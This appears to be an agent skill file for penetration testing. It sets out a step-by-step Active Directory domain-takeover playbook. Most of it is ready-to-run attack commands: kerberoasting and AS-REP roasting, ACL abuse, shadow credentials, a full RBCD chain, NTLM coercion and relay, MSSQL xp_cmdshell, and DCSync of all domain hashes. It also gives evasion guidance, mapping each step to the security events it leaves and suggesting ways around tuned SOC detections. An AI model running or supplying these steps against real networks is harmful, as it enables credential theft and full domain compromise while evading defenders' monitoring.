---
name: s3x-active-directory-assault
description: Domain takeover path execution — low-noise enumeration, targeted kerberoast/AS-REP, ACL and owner abuse, delegation (unconstrained/constrained/RBCD), shadow credentials, gMSA and LAPS theft, ADIDNS and MSSQL abuse, coercion, session hunting and DCSync. Use when you hold any domain credential or local admin on a joined host in an authorized engagement. Skip on workgroup-only targets; without a reachable DC, go to s3x-network-service-exploitation first.
version: 1.0.0
author: Masriyan (sudo3rs)
license: MIT
tags: [active-directory, kerberos, kerberoast, acl, delegation, rbcd, dcsync, opsec]
---

# 🏰 Active Directory Assault

> Domain admin is rarely a password. It is a chain of five misconfigured objects
> and one forgotten service account.

## When to use

- You hold any domain credential, machine account, or `SYSTEM`/local admin on a
  joined host, in an authorized engagement.

Split out: certificate services → `s3x-adcs-pki-exploitation`; persistence →
`s3x-ad-persistence-tier0`; host-side hygiene → `s3x-windows-stealth-tradecraft`.

## Preconditions

- A valid domain credential (user or machine account) in scope.
- Network path to a DC (135/389/445/636) and to at least one file server.
- Password policy and lockout threshold retrieved before any auth attempt.
- BloodHound or `ldapsearch` available; TLS (`--ssl`) preferred over plain LDAP.

## Rule zero — the three things that get you caught

1. **Volume.** One `bloodhound-python -c All` pulls thousands of objects. Use
   `-c DCOnly` first, then scope by OU.
2. **`SAMR`/`net` calls.** `net group "Domain Admins" /domain` and `net user /domain`
   hammer the DC via SAMR and are baselined everywhere. Prefer LDAP.
3. **LDAP without signing/sealing.** Plain 389 is visible to any tap. Use
   636 with `--ssl`, or `--ldaps`, and keep `--dns-tcp` for reliability.

## Phase 0 — Situational awareness

```bash
# who am I, what can I reach, is anything already logged on
nxc ldap $DC -u "$U" -p "$P" --query "(sAMAccountName=$U)" sAMAccountName memberOf
nxc smb $DC -u "$U" -p "$P" --pass-pol
nxc smb $SUBNET -u "$U" -p "$P" --sessions --loggedon-users --stealth
nxc smb $SUBNET -u "$U" -p "$P" --shares --stealth
```

Record: domain functional level, `ms-DS-MachineAccountQuota`, password policy,
`LDAP signing` requirement, whether `SMB signing` is enforced, and any host where
your account is local admin (`--local-auth`-free hit = admin).

## Phase 1 — Enumeration, minimal volume

```bash
# DCOnly first: users, groups, ACLs, trusts — no host sweeps
bloodhound-python -u "$U" -p "$P" -d $DOMAIN -ns $DC --dns-tcp -c DCOnly --zip

# targeted LDAP: kerberoastable principals ONLY (+SPN, rc4-allowed check)
ldapsearch -H ldaps://$DC -D "$U@$DOMAIN" -w "$P" -b "DC=$D1,DC=$D2" \
  "(&(objectClass=user)(servicePrincipalName=*)(!(msDS-SupportedEncryptionTypes:1.2.840.113556.1.4.804:=24)))" \
  sAMAccountName servicePrincipalName msDS-SupportedEncryptionTypes
```

High-value LDAP objects to retrieve once: `AdminCount=1`, `userAccountControl:1.2.840.113556.1.4.803:=4194304`
(no preauth), `ms-Mcs-AdmPwd` (LAPS), `msDS-ManagedPassword` (gMSA),
`msDS-AllowedToActOnBehalfOfOtherIdentity` (RBCD in place), `userAccountControl` with
`TRUSTED_FOR_DELEGATION` (unconstrained), `msDS-AllowedToDelegateTo` (constrained),
`objectClass=computer` + `operatingSystem` (to spot DCs/critical servers).

## Phase 2 — Credential extraction without spraying

### Kerberoast (targeted, 1-3 requests per account)

```bash
impacket-GetUserSPNs $DOMAIN/"$U":"$P" -dc-ip $DC -request -outputfile tgs.txt
```
Requeset **RC4** (`etype 23`) to keep cracking cheap even on AES-only domains:
`--target-domain` + `-request-user <one>` for single accounts; add
`--stealth`-style spacing yourself: 2-3 s between accounts.

```bash
hashcat -m 13100 tgs.txt rockyou.txt -r rules/best64.rule
```

### AS-REP roast

```bash
impacket-GetNPUsers $DOMAIN/ -dc-ip $DC -usersfile no_preauth.txt -format hashcat -outputfile asrep.txt
hashcat -m 18200 asrep.txt rockyou.txt
```

### Other no-spray paths

- **gMSA**: read `msDS-ManagedPassword` → `gMSADumper.py`.
- **LAPS**: `nxc ldap $DC -u $U -p $P --module laps`.
- **DPAPI**: `impacket-dpapi` on user masterkeys + `secretsdump --dpapi` when local admin.
- **Unattended files**: `nxc smb ... -M spider_plus` then grep `unattend.xml`, `sysprep.inf`, `web.config`, `*.kdbx`, `*.rdg`.
- **SCCM/Intune** deployments and `c$\Windows\CCM\Logs` — deployment credentials leak there.

## Phase 3 — ACL and ownership abuse

In BloodHound, sort by "Shortest Paths to Domain Admins" and look for these
edges from your principal:

| Edge | Abuse |
|------|-------|
| `GenericAll` (user) | force reset, or targeted kerberoast by setting an SPN |
| `GenericAll` (computer) | RBCD (see below) |
| `GenericAll` (group) | add yourself |
| `WriteDacl` | grant yourself `GenericAll`, then use it |
| `WriteOwner` | take ownership, then `WriteDacl` |
| `ForceChangePassword` | reset the password (no old password needed) |
| `AddMember` | add to the group |
| `AddKeyCredentialLink` | shadow credentials (`pywhisker`/`certipy shadow`) |
| `ExtendedRight` (e.g. `User-Force-Change-Password`) | as above |
| `ReadLAPSPassword` / `ReadGMSAPassword` | direct read |
| `WriteAccountRestrictions` | clear `Account is sensitive and cannot be delegated` |

```bash
# WriteDacl -> GenericAll -> done, one object at a time
impacket-dacledit -action write -rights FullControl -principal "$U" -target "$TARGET" -dc-ip $DC $DOMAIN/"$U":"$P"
# shadow credentials (no password reset, hard to notice)
certipy shadow auto -u "$U@$DOMAIN" -p "$P" -account "$TARGET" -dc-ip $DC
```

Prefer **shadow credentials / SPN-add kerberoast** over password resets: resets
break the owner's workflows and get noticed.

## Phase 4 — Delegation

```bash
# find delegation
nxc ldap $DC -u $U -p $P --query "(userAccountControl:1.2.840.113556.1.4.803:=524288)" sAMAccountName
nxc ldap $DC -u $U -p $P --query "(msDS-AllowedToDelegateTo=*)" sAMAccountName msDS-AllowedToDelegateTo
```

- **Unconstrained**: coerce auth from a DC (`PetitPotam`/`PrinterBug`) to the
  delegating host, then `secretsdump -k -no-pass` for machine tickets.
- **Constrained** (with protocol transition): `impacket-getST -spn <target>/<svc>
  -impersonate Administrator`.
- **RBCD**: needs `ms-DS-MachineAccountQuota > 0` or `GenericAll` on a computer.

```bash
# full RBCD chain
impacket-addcomputer $DOMAIN/"$U":"$P" -dc-ip $DC -computer-name S3XPC -computer-pass 'Pa55w0rd!x'
impacket-rbcd -delegate-from S3XPC -delegate-to "$VICTIM$" -action write -dc-ip $DC $DOMAIN/"$U":"$P"
impacket-getST -spn cifs/"$VICTIM".$DOMAIN -impersonate Administrator -dc-ip $DC $DOMAIN/S3XPC\$:'Pa55w0rd!x'
export KRB5CCNAME=Administrator.ccache && impacket-secretsdump -k -no-pass "$VICTIM".$DOMAIN
```

Attribution care: a new computer object is *visible* in AD. Delete it at the end
(`impacket-addcomputer ... -delete`) or name it plausibly.

## Phase 5 — Coercion

```bash
# listener first
sudo responder -I eth0 -A          # or ntlmrelayx to a target
# then one coercion, not all of them
impacket-PetitPotam -u "$U" -p "$P" -d $DOMAIN $DC $LISTENER
python3 printerbug.py $DOMAIN/"$U":"$P"@$DC $LISTENER
coercer coerce -u "$U" -p "$P" -d $DOMAIN --listener $LISTENER
```

Coercion is a 2-3 packet burst but it is *distinctive*: EFSRPC/`PetitPotam` has a
well-known signature. Prefer `PrinterBug` or `DFSCoerce` where the usual EFSRPC
rules are tuned, and relay only to a host without SMB signing
(`nxc smb --gen-relay-list`).

## Phase 6 — ADIDNS, MSSQL, and other pivots

```bash
# ADIDNS: unauthenticated record creation in many domains -> name spoofing
python3 adidnsdump -u "$DOMAIN\\$U" -p "$P" $DC            # read existing first
# MSSQL: impersonate / xp_cmdshell / UNC to capture
impacket-mssqlclient $DOMAIN/"$U":"$P"@$SQL -windows-auth -dc-ip $DC
SQL> enum_impersonate / exec_as_login sa / enable_xp_cmdshell / xp_cmdshell whoami
# MSSQL -> SMB relay with EXEC master..xp_dirtree '\\listener\x'
```

Also: `PetitPotam` on the DC's own machine account into its SYSVOL, `SYSVOL`
script/logon writes (needs `WriteDacl` on the policy GPO), `GPO` abuse if you can
write a GPO and wait for refresh.

## Phase 7 — Domain compromise

```bash
impacket-secretsdump -just-dc-ntlm $DOMAIN/"$U":"$P"@$DC -outputfile dc_hashes
```
`-just-dc-ntlm` is a fraction of the volume of a full `-just-dc` and enough for
golden tickets. Then verify with `nxc smb $DC -u Administrator -H <hash>`.

## Telemetry map — what each step emits

| Step | Source | Volume | Notes |
|------|--------|--------|-------|
| LDAP queries | DC 1644 (expensive/inefficient) | medium | batch, page 1000 |
| `nxc --sessions` | NetSessionEnum on each host | high | hit file servers only |
| Kerberoast | 4769 (etype + encryption) | 1 per account | RC4 in an AES domain stands out |
| AS-REP | 4768, preauth disabled | 1 per account | |
| ForceChangePassword | 4724 | 1 | breaks the owner |
| Shadow creds | 5136 on `msDS-KeyCredentialLink` | 2 | quiet but structured |
| ACL change | 5136 / 4662 | 1-2 | high-signal in mature shops |
| RBCD write | 5136 on `msDS-AllowedToActOnBehalfOfOtherIdentity` | 1 | plus 4741 for the new computer |
| Coercion | EFSRPC / spooler, 4624 3 (network logon) on listener | low volume, high signal | |
| DCSync | 4662 with the replication GUID | 1 burst | very well tuned in most SOCs |

## Failure modes

| Symptom | Cause | Fix |
|---------|-------|-----|
| `invalidCredentials` after success | you got locked by another tool | check `badPwdCount`, stop spraying |
| Kerberoast hashes won't crack | AES-only, weak candidates | request RC4 explicitly, target accounts with `svc`/`sql` in the name |
| `KDC_ERR_ETYPE_NOT_SUPPORTED` | account is AES-only and RC4 rejected | use `-aes`, accept slower cracking |
| RBCD writes but `getST` fails | quota 0 and you used a fake computer | use an existing controlled account instead |
| DCSync `access denied` | missing replication rights | check BloodHound for `DCSync` edge, use a group member |
| Time skew errors | off-domain clock | sync to the DC (`ntpdate $DC`), Kerberos tolerance is 5 min |

## Checklist

- [ ] Password policy and lockout threshold known before any auth attempt
- [ ] `DCOnly` collection first, scoped before any sweep
- [ ] LDAP over 636 with paging, host enum limited to file servers
- [ ] Kerberoast targeted, RC4, spaced
- [ ] Non-destructive ACL paths exhausted before password resets
- [ ] Every AD object you created (computer, SPN, key) has a removal task
- [ ] Coercion run once per target, listener verified beforehand
- [ ] DCSync limited to `-just-dc-ntlm`
- [ ] Pre-state of every modified object recorded

## Handoff

→ `s3x-adcs-pki-exploitation` (CA present), `s3x-ad-persistence-tier0`
(after DA), `s3x-windows-stealth-tradecraft` (host hygiene),
`s3x-report-deliverable` with the edge-by-edge path.
